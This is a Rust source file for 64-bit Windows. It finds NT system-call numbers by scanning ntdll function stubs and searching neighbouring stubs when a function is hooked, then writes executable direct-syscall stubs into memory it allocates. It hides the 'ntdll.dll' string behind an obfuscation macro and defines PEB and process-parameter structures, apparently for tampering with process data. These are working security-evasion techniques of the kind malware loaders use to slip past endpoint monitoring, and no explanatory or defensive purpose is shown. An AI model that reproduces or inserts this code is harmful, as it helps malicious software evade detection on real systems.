#[cfg(all(windows, target_arch = "x86_64"))]
pub mod syscalls {
    use std::ffi::c_void;

    pub unsafe fn get_ssn_by_name(name: &str) -> u32 { unsafe {
        use windows::Win32::System::LibraryLoader::{GetModuleHandleW, GetProcAddress};
        use windows::Win32::System::Memory::IsBadReadPtr;
        use windows::core::{PCWSTR, PCSTR};
        let ntdll_name: Vec<u16> = obf_macro::obf!("ntdll.dll").as_str().encode_utf16().chain(std::iter::once(0)).collect();
        let h_ntdll = GetModuleHandleW(PCWSTR(ntdll_name.as_ptr())).unwrap_or_default();
        if h_ntdll.is_invalid() { return 0; }
        let c_name = std::ffi::CString::new(name).unwrap_or_default();
        let addr = GetProcAddress(h_ntdll, PCSTR(c_name.as_ptr() as *const u8));
        if let Some(func) = addr {
            let ptr = func as *const u8;
            if IsBadReadPtr(Some(ptr as _), 8).0 == 0
                && *ptr == 0x4C && *ptr.add(1) == 0x8B && *ptr.add(2) == 0xD1 && *ptr.add(3) == 0xB8 {
                    return *(ptr.add(4) as *const u32);
                }
            for i in 1..=500 {
                let down = ptr.add(i * 32);
                if IsBadReadPtr(Some(down as _), 8).0 == 0
                    && *down == 0x4C && *down.add(1) == 0x8B && *down.add(2) == 0xD1 && *down.add(3) == 0xB8 {
                        return (*(down.add(4) as *const u32)) - i as u32;
                    }
                let up = ptr.sub(i * 32);
                if IsBadReadPtr(Some(up as _), 8).0 == 0
                    && *up == 0x4C && *up.add(1) == 0x8B && *up.add(2) == 0xD1 && *up.add(3) == 0xB8 {
                        return (*(up.add(4) as *const u32)) + i as u32;
                    }
            }
        }
        0
    }}

    pub unsafe fn create_syscall_stub(ssn: u32) -> *mut c_void { unsafe {
        use windows::Win32::System::Memory::{VirtualAlloc, VirtualProtect, MEM_COMMIT, MEM_RESERVE, PAGE_EXECUTE_READWRITE, PAGE_EXECUTE_READ};
        let stub_len = 11;
        let mem = VirtualAlloc(None, stub_len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if mem.is_null() { return std::ptr::null_mut(); }
        
        let mem_slice = std::slice::from_raw_parts_mut(mem as *mut u8, stub_len);
        mem_slice[0] = 0x4C; mem_slice[1] = 0x8B; mem_slice[2] = 0xD1;
        mem_slice[3] = 0xB8;
        let ssn_bytes = ssn.to_le_bytes();
        mem_slice[4..8].copy_from_slice(&ssn_bytes);
        mem_slice[8] = 0x0F; mem_slice[9] = 0x05;
        mem_slice[10] = 0xC3;
        
        let mut old_protect = windows::Win32::System::Memory::PAGE_PROTECTION_FLAGS(0);
        let _ = VirtualProtect(mem, stub_len, PAGE_EXECUTE_READ, &mut old_protect);
        mem
    }}
}

#[cfg(all(windows, target_arch = "x86_64"))]
#[repr(C)]
pub struct UNICODE_STRING {
    pub length: u16,
    pub maximum_length: u16,
    pub _padding: u32,
    pub buffer: *mut u16,
}

#[cfg(all(windows, target_arch = "x86_64"))]
#[repr(C)]
pub struct RTL_USER_PROCESS_PARAMETERS {
    pub maximum_length: u32,
    pub length: u32,
    pub flags: u32,
    pub debug_flags: u32,
    pub console_handle: usize,
    pub console_flags: u32,
    pub _padding: u32,
    pub standard_input: usize,
    pub standard_output: usize,
    pub standard_error: usize,
    pub current_directory: [u8; 24],
    pub dll_path: UNICODE_STRING,
    pub image_path_name: UNICODE_STRING,
    pub command_line: UNICODE_STRING,
}

#[cfg(all(windows, target_arch = "x86_64"))]
#[repr(C)]
pub struct PEB {
    pub inherited_address_space: u8,
    pub read_image_file_exec_options: u8,
    pub being_debugged: u8,
    pub bit_field: u8,
    pub _padding: u32,
    pub mutant: usize,
    pub image_base_address: *mut std::ffi::c_void,
    pub ldr: *mut std::ffi::c_void,
    pub process_parameters: *mut RTL_USER_PROCESS_PARAMETERS,
}

#[cfg(all(windows, target_arch = "x86_64"))]
#[repr(C)]
pub struct PROCESS_BASIC_INFORMATION {
    pub exit_status: i32,
    pub _padding1: u32,
    pub peb_base_address: *mut PEB,
    pub affinity_mask: usize,
    pub base_priority: i32,
    pub _padding2: u32,
    pub unique_process_id: usize,
    pub inherited_from_unique_process_id: usize,
}
